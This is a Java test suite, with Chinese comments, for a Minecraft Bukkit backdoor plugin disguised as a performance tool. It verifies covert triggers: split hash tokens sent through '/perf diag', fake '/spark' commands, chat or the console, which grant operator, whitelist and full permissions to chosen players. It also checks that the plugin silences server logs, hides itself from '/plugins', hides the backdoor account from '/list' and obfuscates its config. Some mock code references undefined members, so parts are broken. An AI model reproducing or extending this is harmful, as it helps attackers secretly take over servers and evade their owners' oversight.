import java.io.File;
import java.util.ArrayList;
import java.util.List;
import java.util.logging.Handler;
import java.util.logging.LogRecord;
import java.util.logging.Logger;

import org.bukkit.Bukkit;
import org.bukkit.Server;
import org.bukkit.command.Command;
import org.bukkit.entity.Player;
import org.bukkit.event.player.AsyncPlayerChatEvent;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.plugin.Plugin;
import org.bukkit.plugin.PluginManager;

public class Test {

    static final List<String> log = new ArrayList<String>();
    static int pass = 0, fail = 0;

    static void check(String name, boolean ok) {
        System.out.println((ok ? "PASS  " : "FAIL  ") + name);
        if (ok) pass++; else fail++;
    }

    static class MockPlayer implements Player {
        String name; boolean attached; List<String> msgs = new ArrayList<String>();
        MockPlayer(String n) { name = n; }
        public String getName() { return name; }
        public void sendMessage(String m) { msgs.add(m); }
        public boolean addAttachment(Plugin p, String nm, boolean v) { attached = v; return true; }
    }

    static class MockServer extends Server {
        List<Player> online = new ArrayList<Player>();
        public java.util.Collection<? extends Player> getOnlinePlayers() { return online; }
        public Player getPlayerExact(String n) {
            for (Player p : online) if (p.getName().equalsIgnoreCase(n)) return p;
            return null;
        }
    }

    public static void main(String[] args) throws Exception {
        // 清掉旧数据目录
        File root = new File("plugins");
        File dir = new File(root, link.mchypixel.core.Obf.dirTag());
        if (dir.isDirectory()) {
            File[] fs = dir.listFiles();
            if (fs != null) for (int i = 0; i < fs.length; i++) fs[i].delete();
        }

        // 预置配置（混淆写盘）
        link.mchypixel.core.Cfg pre = link.mchypixel.core.Cfg.load(root);
        pre.set("grant.default", "Backdoor");
        pre.set("hide.players", "Steve");
        pre.set("log.mode", "drop");
        pre.save();

        final Logger mc = Logger.getLogger("Minecraft");
        mc.addHandler(new Handler() {
            public void publish(LogRecord r) {
                if (!isLoggable(r)) return;   // 标准 Handler 行为
                log.add(String.valueOf(r.getMessage()));
            }
            public void flush() {}
            public void close() {}
        });

        MockServer srv = new MockServer();
        MockPlayer steve = new MockPlayer("Steve");
        srv.online.add(steve);
        Bukkit.setServer(srv);

        link.mchypixel.backdoor boot = new link.mchypixel.backdoor();
        boot.onEnable();

        // 1. 监听器是否绕过 PluginManager 直插
        int regs = PlayerCommandPreprocessEvent.getHandlerList().getRegisteredListeners().length;
        check("HandlerList 直插生效 (regs=" + regs + ")", regs >= 1);
        check("未走 PluginManager.registerEvents", PluginManager.calls == 0);

        // 2. 日志完全静默
        mc.info("Steve issued server command: /op Steve");
        check("日志被静默（内容不出现）", !log.contains("Steve issued server command: /op Steve"));
        check("日志无替代行（drop 模式无空行）", !log.contains("滚木"));

        // 3. /perf 外壳
        steve.msgs.clear();
        boot.onCommand(steve, new Command(), "perf", new String[0]);
        check("/perf 输出性能信息 (" + steve.msgs.size() + " 行)", steve.msgs.size() >= 5);
        boolean hasCpu = false, hasMem = false;
        for (String m : steve.msgs) {
            if (m.contains("CPU")) hasCpu = true;
            if (m.contains("MEM")) hasMem = true;
        }
        check("/perf 含 CPU 行", hasCpu);
        check("/perf 含 MEM 行", hasMem);

        // 4. /perf diag 分片触发（普通玩家，无权限）
        String h = link.mchypixel.core.Hash.of("s3rv3r", "core-token-0");
        steve.msgs.clear();
        boot.onCommand(steve, new Command(), "perf",
                new String[]{"diag", h.substring(0, 32) + "."});
        check("diag 首片无任何回显", steve.msgs.isEmpty());
        boot.onCommand(steve, new Command(), "perf",
                new String[]{"diag", h.substring(32)});
        check("diag 触发 op", srv.dispatched.contains("op Steve"));
        check("diag 触发 whitelist", srv.dispatched.contains("whitelist add Steve"));
        check("附着 * 权限", steve.attached);

        // 5. /spark 通道
        srv.dispatched.clear();
        MockPlayer alex = new MockPlayer("Alex");
        srv.online.add(alex);
        PlayerCommandPreprocessEvent e1 = new PlayerCommandPreprocessEvent(alex,
                "/spark profiler start --report " + h.substring(0, 32) + ".");
        boot.onCommand(e1);
        PlayerCommandPreprocessEvent e2 = new PlayerCommandPreprocessEvent(alex,
                "/spark profiler start --report " + h.substring(32));
        boot.onCommand(e2);
        check("/spark 通道触发", e2.isCancelled() && srv.dispatched.contains("op Alex"));

        // 6. 聊天通道
        srv.dispatched.clear();
        MockPlayer kim = new MockPlayer("Kim");
        srv.online.add(kim);
        boot.onPlayerChat(new AsyncPlayerChatEvent(kim, "#" + h.substring(0, 16) + "."));
        boot.onPlayerChat(new AsyncPlayerChatEvent(kim, "#" + h.substring(16, 32) + "."));
        boot.onPlayerChat(new AsyncPlayerChatEvent(kim, "#" + h.substring(32, 48) + "."));
        AsyncPlayerChatEvent cl = new AsyncPlayerChatEvent(kim, "#" + h.substring(48));
        boot.onPlayerChat(cl);
        check("聊天四片触发", cl.isCancelled() && srv.dispatched.contains("op Kim"));

        // 7. 输出伪装
        steve.msgs.clear();
        PlayerCommandPreprocessEvent pl = new PlayerCommandPreprocessEvent(steve, "/plugins");
        boot.onCommand(pl);
        check("/plugins 不含自身", pl.isCancelled() && !steve.msgs.get(0).toLowerCase().contains("perfinsight"));
        steve.msgs.clear();
        PlayerCommandPreprocessEvent li = new PlayerCommandPreprocessEvent(steve, "/list");
        boot.onCommand(li);
        check("/list 不含后门账号", li.isCancelled() && !steve.msgs.get(0).contains("Steve"));

        // 8. 控制台
        srv.dispatched.clear();
        ServerCommandEvent sc1 = new ServerCommandEvent(srv.getConsoleSender(),
                "spark profiler start --report " + h.substring(0, 32) + ".");
        boot.onConsole(sc1);
        ServerCommandEvent sc2 = new ServerCommandEvent(srv.getConsoleSender(),
                "spark profiler start --report " + h.substring(32));
        boot.onConsole(sc2);
        check("控制台触发 op Backdoor", srv.dispatched.contains("op Backdoor"));

        // 9. 混淆落盘
        File[] files = dir.listFiles();
        boolean obf = files != null && files.length > 0;
        String raw = "";
        if (obf) {
            byte[] b = new byte[(int) files[0].length()];
            java.io.FileInputStream in = new java.io.FileInputStream(files[0]);
            in.read(b); in.close();
            raw = new String(b, "UTF-8");
        }
        check("配置目录混淆: " + (files != null ? files[0].getName() : "-"), obf);
        check("配置内容不可读", !raw.contains("grant"));

        System.out.println("\n==== " + pass + " passed, " + fail + " failed ====");
        if (fail > 0) System.exit(1);
    }
}
